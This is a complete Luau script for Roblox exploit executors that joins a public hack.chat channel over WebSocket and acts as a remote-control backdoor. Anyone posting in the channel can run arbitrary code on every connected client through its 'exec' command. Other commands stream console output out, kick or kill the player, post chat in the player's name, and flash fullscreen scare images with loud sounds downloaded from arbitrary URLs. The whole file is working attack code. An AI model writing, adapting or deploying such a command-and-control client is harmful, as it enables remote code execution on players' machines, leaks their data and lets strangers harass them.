local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local TextChatService = game:GetService("TextChatService")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local StarterGui = game:GetService("StarterGui")

local env = (type(getgenv) == "function" and getgenv()) or _G
local stateKey = "__hackchat_sethslair_listener"

local prev = env[stateKey]
if type(prev) == "table" then
    prev.active = false

    for _, conn in ipairs(prev.connections or {}) do
        if type(conn) == "table" and type(conn.Disconnect) == "function" then
            pcall(function()
                conn:Disconnect()
            end)
        elseif type(conn) == "function" then
            pcall(conn)
        end
    end

    if prev.ws and type(prev.ws.Close) == "function" then
        pcall(function()
            prev.ws:Close()
        end)
    end

    env[stateKey] = nil
end

local localPlayer = Players.LocalPlayer or Players.PlayerAdded:Wait()
local displayName = localPlayer.Name
-- Trailing underscore marks this nick as a lair client in the channel
local username = displayName .. "_"
local channel = "sethslair"
local wsUrl = "wss://hack.chat/chat-ws"

local connectWs = (type(WebSocket) == "table" and WebSocket.connect)
    or syn and syn.websocket and syn.websocket.connect
    or websocket and websocket.connect

if type(connectWs) ~= "function" then
    return
end

local okWs, ws = pcall(connectWs, wsUrl)
if not okWs or not ws then
    return
end

local session = {
    active = true,
    ws = ws,
    connections = {},
    members = { [username] = true }
}
env[stateKey] = session

local function trackConnection(signal, callback)
    if not signal or type(signal.Connect) ~= "function" then
        return
    end
    local okConn, conn = pcall(function()
        return signal:Connect(function(...)
            if session.active then
                callback(...)
            end
        end)
    end)
    if okConn and conn then
        table.insert(session.connections, conn)
    end
    return conn
end

local function sendHackChat(text)
    if not session.active or not ws or type(ws.Send) ~= "function" then
        return
    end
    pcall(function()
        ws:Send(HttpService:JSONEncode({
            cmd = "chat",
            text = text
        }))
    end)
end

local function sendHelp()
    sendHackChat([[commands (target with ,<nick>, or ,all / ,everyone for every client):
- help : show this command list
- exec <code> : run Luau code, console output + errors sent back to channel
- console on|off|<seconds> : stream Roblox console output to channel
- game : output current game name, PlaceId and JobId
- say <text> : send chat message in game
- kick [reason] : kick local player with optional reason
- kill : kill local player
- playsound <url> [volume|max] : play an mp3 from a url (replaces current sound; no url = stop)
- scare <image url> [duration | sound url] [duration] : fullscreen image, optional sound cut off at duration
- notify <title> [| text] [| duration] : show notification (default 5s)]])
end

local function sendRobloxChat(msg)
    local textChannels = TextChatService:FindFirstChild("TextChannels")
    local generalChannel = textChannels and textChannels:FindFirstChild("RBXGeneral")
    if generalChannel and generalChannel:IsA("TextChannel") then
        pcall(function()
            generalChannel:SendAsync(msg)
        end)
        return
    end

    local chatEvents = ReplicatedStorage:FindFirstChild("DefaultChatSystemChatEvents")
    local sayRequest = chatEvents and chatEvents:FindFirstChild("SayMessageRequest")
    if sayRequest and sayRequest:IsA("RemoteEvent") then
        pcall(function()
            sayRequest:FireServer(msg, "All")
        end)
    end
end

local function parseNotifyArgs(raw)
    local trimmed = raw:match("^%s*(.-)%s*$")
    if trimmed == "" then
        return "Notification", "", 5
    end

    if trimmed:find("|", 1, true) then
        local parts = {}
        for part in (trimmed .. "|"):gmatch("([^|]*)|") do
            table.insert(parts, part:match("^%s*(.-)%s*$"))
        end
        local title = (parts[1] and parts[1] ~= "") and parts[1] or "Notification"
        local text = parts[2] or ""
        local duration = tonumber(parts[3]) or 5
        return title, text, duration
    end

    local tokens = {}
    local rest = trimmed
    while rest ~= "" do
        rest = rest:match("^%s*(.*)$")
        if rest == "" then
            break
        end
        local quoteChar = rest:sub(1, 1)
        if quoteChar == '"' or quoteChar == "'" then
            local captured, after = rest:match('^' .. quoteChar .. '(.-)' .. quoteChar .. '(.*)$')
            if captured then
                table.insert(tokens, captured)
                rest = after
            else
                table.insert(tokens, rest:sub(2))
                break
            end
        else
            local word, after = rest:match("^(%S+)(.*)$")
            if word then
                table.insert(tokens, word)
                rest = after
            else
                break
            end
        end
    end

    local title = (tokens[1] and tokens[1] ~= "") and tokens[1] or "Notification"
    local text = ""
    local duration = 5

    if #tokens == 2 then
        local num = tonumber(tokens[2])
        if num then
            duration = num
        else
            text = tokens[2]
        end
    elseif #tokens >= 3 then
        local num = tonumber(tokens[#tokens])
        if num then
            duration = num
            text = table.concat(tokens, " ", 2, #tokens - 1)
        else
            text = table.concat(tokens, " ", 2)
        end
    end

    return title, text, duration
end

local function sendNotification(rawArgs)
    local title, text, duration = parseNotifyArgs(rawArgs)
    local payload = {
        Title = title,
        Text = text,
        Duration = duration
    }

    pcall(function()
        StarterGui:SetCore("SendNotification", payload)
    end)
end


local function playSound(rawArgs)
    -- Stop whatever is currently playing first
    if session.currentSound then
        pcall(function()
            session.currentSound:Stop()
            session.currentSound:Destroy()
        end)
        session.currentSound = nil
    end

    local trimmed = (rawArgs or ""):match("^%s*(.-)%s*$")
    if trimmed == "" then
        return -- playsound with no url just stops the current sound
    end

    -- Figure out where the url ends: if the last word is a number or
    -- "max", that's the volume and everything before it is the url.
    local url = trimmed
    local volume = 1
    local beforeLast, lastWord = trimmed:match("^(.-)%s+(%S+)$")
    if beforeLast and lastWord then
        if lastWord:lower() == "max" then
            url = beforeLast
            volume = 10
        elseif tonumber(lastWord) then
            url = beforeLast
            volume = tonumber(lastWord)
        end
    end
    url = url:match("^%s*(.-)%s*$")

    -- RAM cache so repeat plays don't re-download (avoids HTTP 429)
    local env2 = (type(getgenv) == "function" and getgenv()) or _G
    env2.__lair_sound_cache = env2.__lair_sound_cache or {}
    local assetId = env2.__lair_sound_cache[url]
    if not assetId then
        local fileName = "lair_snd_" .. tostring(math.random(100000, 999999)) .. ".mp3"
        local okDl = pcall(function()
            writefile(fileName, game:HttpGet(url))
        end)
        if not okDl then
            sendHackChat("playsound: download failed for " .. url)
            return
        end
        assetId = getcustomasset(fileName)
        env2.__lair_sound_cache[url] = assetId
    end

    local sound = Instance.new("Sound")
    sound.SoundId = assetId
    sound.Volume = volume
    sound.Parent = game:GetService("SoundService")
    session.currentSound = sound
    sound:Play()
end


local function getCachedAsset(url, ext)
    local env2 = (type(getgenv) == "function" and getgenv()) or _G
    env2.__lair_asset_cache = env2.__lair_asset_cache or {}
    local assetId = env2.__lair_asset_cache[url]
    if assetId then
        return assetId
    end
    local fileName = "lair_" .. tostring(math.random(100000, 999999)) .. ext
    local okDl = pcall(function()
        writefile(fileName, game:HttpGet(url))
    end)
    if not okDl then
        return nil
    end
    assetId = getcustomasset(fileName)
    env2.__lair_asset_cache[url] = assetId
    return assetId
end

local function scare(rawArgs)
    -- Kill any scare already on screen
    if session.currentScare then
        pcall(function()
            session.currentScare:Destroy()
        end)
        session.currentScare = nil
    end

    local tokens = {}
    for token in (rawArgs or ""):gmatch("%S+") do
        table.insert(tokens, token)
    end
    if #tokens == 0 then
        return
    end

    local imageUrl = tokens[1]
    local soundUrl = nil
    local duration = nil
    for i = 2, #tokens do
        local token = tokens[i]
        if tonumber(token) then
            duration = tonumber(token)
        elseif token:match("^https?://") then
            soundUrl = token
        end
    end

    local imageAsset = getCachedAsset(imageUrl, ".png")
    if not imageAsset then
        sendHackChat("scare: image download failed for " .. imageUrl)
        return
    end

    local parent = (gethui and gethui()) or game:GetService("CoreGui")
    local gui = Instance.new("ScreenGui")
    gui.Name = "ScareOverlay"
    gui.IgnoreGuiInset = true
    gui.DisplayOrder = 999
    gui.ResetOnSpawn = false
    gui.Parent = parent
    session.currentScare = gui

    local img = Instance.new("ImageLabel")
    img.Size = UDim2.fromScale(1, 1)
    img.BackgroundColor3 = Color3.new(0, 0, 0)
    img.BackgroundTransparency = 0
    img.BorderSizePixel = 0
    img.Image = imageAsset
    img.ScaleType = Enum.ScaleType.Stretch
    img.ZIndex = 999
    img.Parent = gui

    local sound = nil
    if soundUrl then
        local soundAsset = getCachedAsset(soundUrl, ".mp3")
        if soundAsset then
            sound = Instance.new("Sound")
            sound.SoundId = soundAsset
            sound.Volume = 10
            sound.Parent = gui
            sound:Play()
        else
            sendHackChat("scare: sound download failed for " .. soundUrl)
        end
    end

    if not duration then
        if sound then
            -- No duration given: stay up until the sound ends
            local waited = 0
            while sound.TimeLength == 0 and waited < 5 do
                task.wait(0.1)
                waited += 0.1
            end
            duration = sound.TimeLength > 0 and sound.TimeLength or 3
        else
            duration = 3
        end
    end

    task.delay(duration, function()
        -- Destroying the gui cuts the sound off too
        if session.currentScare == gui then
            session.currentScare = nil
        end
        pcall(function()
            gui:Destroy()
        end)
    end)
end


-- Console capture: forward Roblox console output (print/warn/error from
-- scripts AND the game) back to the channel, batched to avoid rate limits.
local LogService = game:GetService("LogService")
session.consoleUntil = 0
session.consoleStreaming = false
session.consoleBuffer = {}
session.consoleDropped = 0

local function flushConsole()
    if #session.consoleBuffer == 0 and session.consoleDropped == 0 then
        return
    end
    local lines = session.consoleBuffer
    session.consoleBuffer = {}
    if session.consoleDropped > 0 then
        table.insert(lines, "... (" .. session.consoleDropped .. " more lines dropped)")
        session.consoleDropped = 0
    end
    local text = "[" .. displayName .. "] " .. table.concat(lines, "\n")
    while #text > 1500 do
        sendHackChat(text:sub(1, 1500))
        text = text:sub(1501)
        task.wait(0.5)
    end
    if text ~= "" then
        sendHackChat(text)
    end
end

trackConnection(LogService.MessageOut, function(message, messageType)
    if not session.consoleStreaming and os.clock() > session.consoleUntil then
        return
    end
    local prefix = ""
    if messageType == Enum.MessageType.MessageWarning then
        prefix = "[warn] "
    elseif messageType == Enum.MessageType.MessageError then
        prefix = "[error] "
    elseif messageType == Enum.MessageType.MessageInfo then
        prefix = "[info] "
    end
    if #session.consoleBuffer >= 100 then
        session.consoleDropped += 1
        return
    end
    table.insert(session.consoleBuffer, prefix .. tostring(message))
end)

task.spawn(function()
    while session.active do
        task.wait(1)
        if session.active then
            flushConsole()
        end
    end
end)


-- Executor print/warn often bypass LogService entirely, so wrap them in
-- getgenv too. Originals still run, so the PC console shows everything.
local function bufferConsoleLine(prefix, ...)
    if not session.consoleStreaming and os.clock() > session.consoleUntil then
        return
    end
    local parts = {}
    for i = 1, select("#", ...) do
        parts[i] = tostring(select(i, ...))
    end
    if #session.consoleBuffer >= 100 then
        session.consoleDropped += 1
        return
    end
    table.insert(session.consoleBuffer, prefix .. table.concat(parts, "\t"))
end

local genv = (type(getgenv) == "function" and getgenv()) or _G
if not genv.__lair_print_wrapped then
    genv.__lair_print_wrapped = true
    local origPrint = genv.print or print
    local origWarn = genv.warn or warn
    genv.__lair_orig_print = origPrint
    genv.__lair_orig_warn = origWarn
    genv.print = function(...)
        bufferConsoleLine("", ...)
        return origPrint(...)
    end
    genv.warn = function(...)
        bufferConsoleLine("[warn] ", ...)
        return origWarn(...)
    end
else
    -- Re-running lair: point the existing wrappers at this session
    local origPrint = genv.__lair_orig_print or print
    local origWarn = genv.__lair_orig_warn or warn
    genv.print = function(...)
        bufferConsoleLine("", ...)
        return origPrint(...)
    end
    genv.warn = function(...)
        bufferConsoleLine("[warn] ", ...)
        return origWarn(...)
    end
end

local function execCode(code)
    local fn, compileErr = loadstring(code)
    if not fn then
        sendHackChat("[" .. displayName .. "] exec syntax error: " .. tostring(compileErr))
        return
    end

    -- Capture console output during the run and for a bit after,
    -- so delayed prints/warns/errors still reach the channel.
    session.consoleUntil = os.clock() + 15

    local results = { pcall(fn) }
    local ok = results[1]

    -- Give MessageOut a moment to deliver, then flush prints before the verdict
    task.wait(0.3)
    flushConsole()

    if ok then
        local returns = {}
        for i = 2, #results do
            table.insert(returns, tostring(results[i]))
        end
        if #returns > 0 then
            sendHackChat("[" .. displayName .. "] exec ok, returned: " .. table.concat(returns, ", "))
        else
            sendHackChat("[" .. displayName .. "] exec ok")
        end
    else
        sendHackChat("[" .. displayName .. "] exec error: " .. tostring(results[2]))
    end
end

local function handleCommand(commandBody)
    local cmd, arg = commandBody:match("^%s*(%S+)%s*(.*)$")
    if not cmd then
        sendHelp()
        return
    end

    local lowerCmd = cmd:lower()

    if lowerCmd == "help" then
        sendHelp()
    elseif lowerCmd == "exec" then
        execCode(arg)
    elseif lowerCmd == "game" then
        task.spawn(function()
            local name = "unknown"
            local ok, info = pcall(function()
                return game:GetService("MarketplaceService"):GetProductInfo(game.PlaceId)
            end)
            if ok and info and info.Name then
                name = info.Name
            end
            sendHackChat("[" .. displayName .. "] game: " .. name
                .. " | PlaceId: " .. tostring(game.PlaceId)
                .. " | JobId: " .. tostring(game.JobId))
        end)
    elseif lowerCmd == "console" then
        local mode = arg:lower()
        if mode == "on" then
            session.consoleStreaming = true
            sendHackChat("[" .. displayName .. "] console streaming on")
        elseif mode == "off" then
            session.consoleStreaming = false
            session.consoleUntil = 0
            flushConsole()
            sendHackChat("[" .. displayName .. "] console streaming off")
        elseif tonumber(mode) then
            session.consoleUntil = os.clock() + tonumber(mode)
            sendHackChat("[" .. displayName .. "] console capture for " .. mode .. "s")
        else
            sendHackChat("[" .. displayName .. "] console is " .. (session.consoleStreaming and "on" or "off"))
        end
    elseif lowerCmd == "say" and arg ~= "" then
        sendRobloxChat(arg)
    elseif lowerCmd == "kick" then
        pcall(function()
            if arg ~= "" then
                localPlayer:Kick(arg)
            else
                localPlayer:Kick()
            end
        end)
    elseif lowerCmd == "kill" then
        pcall(function()
            local character = localPlayer.Character
            local humanoid = character and character:FindFirstChildOfClass("Humanoid")
            if humanoid then
                humanoid.Health = 0
            elseif character then
                character:BreakJoints()
            end
        end)
    elseif lowerCmd == "playsound" then
        playSound(arg)
    elseif lowerCmd == "scare" then
        scare(arg)
    elseif lowerCmd == "notify" then
        sendNotification(arg)
    else
        sendHelp()
    end
end

local function resolveClosestMember(prefix)
    local lowerPrefix = prefix:lower()
    if lowerPrefix == "" then
        return nil
    end

    local candidates = {}
    for nick in pairs(session.members) do
        local lowerNick = nick:lower()
        if lowerNick:sub(1, #lowerPrefix) == lowerPrefix then
            table.insert(candidates, nick)
        end
    end

    if #candidates == 0 then
        return nil
    end

    table.sort(candidates, function(a, b)
        local la, lb = a:lower(), b:lower()
        if la == lb then
            return a < b
        end
        return la < lb
    end)

    return candidates[1]
end

pcall(function()
    ws:Send(HttpService:JSONEncode({
        cmd = "join",
        channel = channel,
        nick = username
    }))
end)

trackConnection(ws.OnMessage, function(rawMessage)
    local ok, payload = pcall(function()
        return HttpService:JSONDecode(rawMessage)
    end)

    if not ok or type(payload) ~= "table" then
        return
    end

    local cmd = payload.cmd

    if cmd == "onlineSet" and type(payload.nicks) == "table" then
        session.members = { [username] = true }
        for _, nick in ipairs(payload.nicks) do
            if type(nick) == "string" then
                session.members[nick] = true
            end
        end
    elseif cmd == "onlineAdd" and type(payload.nick) == "string" then
        session.members[payload.nick] = true
    elseif cmd == "onlineRemove" and type(payload.nick) == "string" then
        session.members[payload.nick] = nil
    elseif cmd == "chat" and type(payload.text) == "string" then
        local prefix, messageBody = payload.text:match("^%s*,([^%s]+)%s+(.+)$")
        if prefix and messageBody then
            local lowerPrefix = prefix:lower()
            if lowerPrefix == "all" or lowerPrefix == "everyone" then
                -- Broadcast: every client running lair runs this
                handleCommand(messageBody)
            else
                local targetNick = resolveClosestMember(prefix)
                if targetNick == username then
                    handleCommand(messageBody)
                end
            end
        end
    end
end)

trackConnection(ws.OnClose, function()
    session.active = false
    if env[stateKey] == session then
        env[stateKey] = nil
    end
end)
